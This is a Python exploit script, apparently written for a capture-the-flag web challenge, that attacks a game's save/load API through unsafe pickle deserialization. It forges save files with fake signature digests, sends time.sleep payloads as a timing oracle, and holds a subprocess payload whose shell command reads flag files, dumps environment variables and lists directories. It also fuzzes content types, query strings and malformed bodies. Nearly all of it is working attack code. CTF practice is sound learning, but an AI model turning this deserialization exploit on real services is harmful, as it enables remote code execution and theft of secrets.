#!/usr/bin/env python3
import argparse
import base64
import binascii
import http.cookiejar
import json
import os
import pickle
import statistics
import string
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


DEFAULT_BASE = "http://chal3.teagod.tech:8001/"


class SleepPayload:
    def __init__(self, seconds):
        self.seconds = seconds

    def __reduce__(self):
        import time as time_module

        return (time_module.sleep, (self.seconds,))


class ExecPayload:
    def __init__(self, command):
        self.command = command

    def __reduce__(self):
        import subprocess

        return (subprocess.check_output, (["sh", "-c", self.command],))


def now_stamp():
    return time.strftime("%Y%m%d-%H%M%S")


def ensure_dir(path):
    path.mkdir(parents=True, exist_ok=True)
    return path


def write_bytes(path, data):
    path.write_bytes(data)
    return str(path)


def write_text(path, data):
    path.write_text(data, encoding="utf-8")
    return str(path)


def safe_json(data):
    try:
        return json.loads(data.decode("utf-8", "replace"))
    except Exception:
        return None


class Client:
    def __init__(self, base, out_dir, timeout):
        self.base = base.rstrip("/") + "/"
        self.out_dir = out_dir
        self.timeout = timeout
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))
        self.action_token = ""
        self.counter = 0

    def url(self, path):
        return urllib.parse.urljoin(self.base, path.lstrip("/"))

    def request(self, method, path, body=None, headers=None, save_prefix=None):
        self.counter += 1
        req_headers = dict(headers or {})
        data = body
        if data is not None and not isinstance(data, (bytes, bytearray)):
            data = bytes(data)
        req = urllib.request.Request(self.url(path), data=data, headers=req_headers, method=method)
        started = time.monotonic()
        status = None
        response_headers = {}
        response_body = b""
        error = None
        try:
            with self.opener.open(req, timeout=self.timeout) as resp:
                status = resp.status
                response_headers = dict(resp.headers.items())
                response_body = resp.read()
        except urllib.error.HTTPError as exc:
            status = exc.code
            response_headers = dict(exc.headers.items())
            response_body = exc.read()
            error = f"HTTPError:{exc.code}"
        except Exception as exc:
            error = type(exc).__name__ + ":" + str(exc)
        elapsed = time.monotonic() - started
        parsed = safe_json(response_body)
        if isinstance(parsed, dict) and parsed.get("actionToken"):
            self.action_token = parsed["actionToken"]
        artifact = None
        if save_prefix is not None:
            artifact = self.out_dir / f"{self.counter:03d}-{save_prefix}.bin"
            artifact.write_bytes(response_body)
        return {
            "method": method,
            "path": path,
            "status": status,
            "elapsed": elapsed,
            "headers": response_headers,
            "body_len": len(response_body),
            "body_preview": response_body[:300].decode("utf-8", "replace"),
            "json": parsed,
            "error": error,
            "artifact": str(artifact) if artifact else None,
        }, response_body

    def state(self):
        result, body = self.request("GET", "/api/state", headers={"Accept": "application/json"}, save_prefix="state")
        if not self.action_token:
            raise RuntimeError(f"no action token from /api/state: {result}")
        return result, body

    def save(self):
        headers = {
            "Accept": "application/octet-stream",
            "X-Action-Token": self.action_token,
        }
        result, body = self.request("POST", "/api/save", headers=headers, save_prefix="fresh-save")
        if result["status"] != 200:
            raise RuntimeError(f"/api/save failed: {result}")
        return result, body

    def load(self, body, content_type="application/octet-stream", path="/api/load", accept="application/json"):
        headers = {
            "Accept": accept,
            "Content-Type": content_type,
            "X-Action-Token": self.action_token,
        }
        return self.request("POST", path, body=body, headers=headers)


def parse_save(raw):
    outer = raw.strip()
    outer_text = outer.decode("ascii")
    decoded = bytes.fromhex(outer_text)
    decoded_text = decoded.decode("ascii")
    b64 = decoded_text[:-64]
    digest = decoded_text[-64:]
    if len(digest) != 64 or any(c not in string.hexdigits for c in digest):
        raise ValueError(f"trailing digest does not look like 64 hex chars: {digest!r}")
    pickle_bytes = base64.b64decode(b64)
    return {
        "outer_hex_len": len(outer_text),
        "inner_len": len(decoded_text),
        "b64_len": len(b64),
        "digest": digest,
        "pickle_len": len(pickle_bytes),
        "b64": b64,
        "pickle_sha256_like_note": "not computed here; digest is server signer, not assumed SHA256",
        "pickle_bytes": pickle_bytes,
    }


def frame_save(pickle_bytes, digest_text):
    inner = base64.b64encode(pickle_bytes) + digest_text.encode("ascii")
    return binascii.hexlify(inner)


def classify(result):
    parsed = result.get("json")
    if isinstance(parsed, dict):
        keys = sorted(parsed.keys())
        if "error" in parsed:
            return "json-error:" + str(parsed.get("error"))[:120]
        if "cucumbers" in parsed or "message" in parsed:
            return "json-state:" + ",".join(keys[:12])
        return "json:" + ",".join(keys[:12])
    if result.get("error"):
        return "transport-error:" + result["error"]
    return f"raw-status-{result.get('status')}:len-{result.get('body_len')}"


def one_probe(client, label, body, content_type="application/octet-stream", path="/api/load", repeats=1):
    rows = []
    for i in range(repeats):
        result, response_body = client.load(body, content_type=content_type, path=path)
        row = {
            "label": label,
            "repeat": i,
            "content_type": content_type,
            "path": path,
            "elapsed": result["elapsed"],
            "status": result["status"],
            "class": classify(result),
            "error": result.get("error"),
            "body_preview": result.get("body_preview"),
        }
        rows.append(row)
    return rows


def median_elapsed(rows):
    vals = [r["elapsed"] for r in rows]
    return statistics.median(vals) if vals else None


def build_payloads(sleep_seconds):
    inert = pickle.dumps({"probe": "inert-bad-digest", "nonce": f"inert-{now_stamp()}"}, protocol=5)
    sleep_payload = pickle.dumps(SleepPayload(sleep_seconds), protocol=5)
    exfil_cmd = (
        "NONCE='NHNC_CDX_RCE_NONCE_PLACEHOLDER'; "
        "echo BEGIN_$NONCE; "
        "cat /flag /flag.txt /flag* /app/flag /app/flag.txt /app/flag* 2>/dev/null; "
        "env | sort; "
        "ls -la / /app 2>/dev/null; "
        "echo END_$NONCE"
    )
    exfil = pickle.dumps(ExecPayload(exfil_cmd), protocol=5)
    return inert, sleep_payload, exfil


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--base", default=os.environ.get("CUCUMBER_BASE", DEFAULT_BASE))
    parser.add_argument("--out", default="oracle-output")
    parser.add_argument("--sleep", type=float, default=8.0)
    parser.add_argument("--repeats", type=int, default=3)
    parser.add_argument("--timeout", type=float, default=15.0)
    args = parser.parse_args()

    script_dir = Path(__file__).resolve().parent
    out_dir = ensure_dir(script_dir / args.out)
    run_dir = ensure_dir(out_dir / now_stamp())
    results_path = run_dir / "results.jsonl"

    client = Client(args.base, run_dir, args.timeout)
    all_rows = []

    state_result, _ = client.state()
    all_rows.append({"label": "state", "result": state_result})

    save_result, fresh_save = client.save()
    all_rows.append({"label": "save", "result": save_result})
    fresh_path = write_bytes(run_dir / "fresh-live-save.bak", fresh_save)
    parsed = parse_save(fresh_save)
    write_text(
        run_dir / "fresh-save-parsed.json",
        json.dumps({k: v for k, v in parsed.items() if k != "pickle_bytes"}, indent=2, sort_keys=True),
    )
    write_bytes(run_dir / "fresh-live.pickle", parsed["pickle_bytes"])

    baseline_rows = one_probe(client, "baseline-valid-load", fresh_save, repeats=args.repeats)
    all_rows.extend(baseline_rows)

    inert_pickle, sleep_pickle, exfil_pickle = build_payloads(args.sleep)
    write_bytes(run_dir / "inert-probe.pickle", inert_pickle)
    write_bytes(run_dir / "sleep-probe.pickle", sleep_pickle)
    write_bytes(run_dir / "exfil-probe-template.pickle", exfil_pickle)

    zero_digest = "0" * 64
    nonhex_digest = "Z" * 64
    inert_zero = frame_save(inert_pickle, zero_digest)
    sleep_zero = frame_save(sleep_pickle, zero_digest)
    inert_nonhex = frame_save(inert_pickle, nonhex_digest)
    sleep_nonhex = frame_save(sleep_pickle, nonhex_digest)
    write_bytes(run_dir / "inert-zero-digest.bak", inert_zero)
    write_bytes(run_dir / "sleep-zero-digest.bak", sleep_zero)
    write_bytes(run_dir / "inert-nonhex-digest.bak", inert_nonhex)
    write_bytes(run_dir / "sleep-nonhex-digest.bak", sleep_nonhex)

    primary_cases = [
        ("inert-zero-digest", inert_zero),
        ("sleep-zero-digest", sleep_zero),
        ("inert-nonhex-digest", inert_nonhex),
        ("sleep-nonhex-digest", sleep_nonhex),
    ]
    for label, body in primary_cases:
        rows = one_probe(client, label, body, repeats=args.repeats)
        all_rows.extend(rows)

    alternate_cases = []
    for ctype in ["application/json", "application/x-www-form-urlencoded", "text/plain", "multipart/form-data; boundary=x"]:
        alternate_cases.append((f"sleep-zero-ctype-{ctype}", sleep_zero, ctype, "/api/load"))
    for q in ["?data=1", "?save=1", "?file=1", "?hex=1", "?debug=1"]:
        alternate_cases.append((f"sleep-zero-query-{q[1:]}", sleep_zero, "application/octet-stream", "/api/load" + q))
    malformed = {
        "malformed-outer-hex": b"zz" + sleep_zero,
        "truncated-digest-63": frame_save(sleep_pickle, "0" * 63),
        "oversized-digest-65": frame_save(sleep_pickle, "0" * 65),
        "empty-body": b"",
        "inner-only-not-outer-hex": base64.b64encode(sleep_pickle) + zero_digest.encode(),
        "valid-save-plus-sleep-junk": fresh_save + b"\n" + sleep_zero,
        "sleep-plus-nul": sleep_zero + b"00",
        "short-hex-decodes-empty-digest": binascii.hexlify(base64.b64encode(sleep_pickle)),
    }
    for label, body in malformed.items():
        alternate_cases.append((label, body, "application/octet-stream", "/api/load"))

    for label, body, ctype, path in alternate_cases:
        rows = one_probe(client, label, body, content_type=ctype, path=path, repeats=1)
        all_rows.extend(rows)

    with results_path.open("w", encoding="utf-8") as f:
        for row in all_rows:
            f.write(json.dumps(row, sort_keys=True) + "\n")

    grouped = {}
    for row in all_rows:
        label = row.get("label")
        if "elapsed" in row:
            grouped.setdefault(label, []).append(row)

    summary = {
        "base": args.base,
        "fresh_save_path": fresh_path,
        "results_path": str(results_path),
        "parsed_save": {k: v for k, v in parsed.items() if k != "pickle_bytes"},
        "groups": {
            label: {
                "count": len(rows),
                "median_elapsed": median_elapsed(rows),
                "classes": sorted(set(r.get("class", "") for r in rows)),
                "elapsed_values": [r["elapsed"] for r in rows],
            }
            for label, rows in grouped.items()
        },
    }

    base_sleep = summary["groups"].get("sleep-zero-digest", {}).get("median_elapsed")
    base_inert = summary["groups"].get("inert-zero-digest", {}).get("median_elapsed")
    nonhex_sleep = summary["groups"].get("sleep-nonhex-digest", {}).get("median_elapsed")
    nonhex_inert = summary["groups"].get("inert-nonhex-digest", {}).get("median_elapsed")
    positives = []
    if base_sleep is not None and base_inert is not None and base_sleep - base_inert > args.sleep * 0.65:
        positives.append("sleep-zero-digest")
    if nonhex_sleep is not None and nonhex_inert is not None and nonhex_sleep - nonhex_inert > args.sleep * 0.65:
        positives.append("sleep-nonhex-digest")
    for label, rows in grouped.items():
        if label.startswith("sleep-") or label.startswith("malformed") or label.startswith("truncated") or label.startswith("oversized"):
            med = median_elapsed(rows)
            if med is not None and med > args.sleep * 0.65:
                positives.append(label)
    summary["positive_sleep_oracles"] = sorted(set(positives))
    write_text(run_dir / "summary.json", json.dumps(summary, indent=2, sort_keys=True))
    print(json.dumps(summary, indent=2, sort_keys=True))


if __name__ == "__main__":
    main()
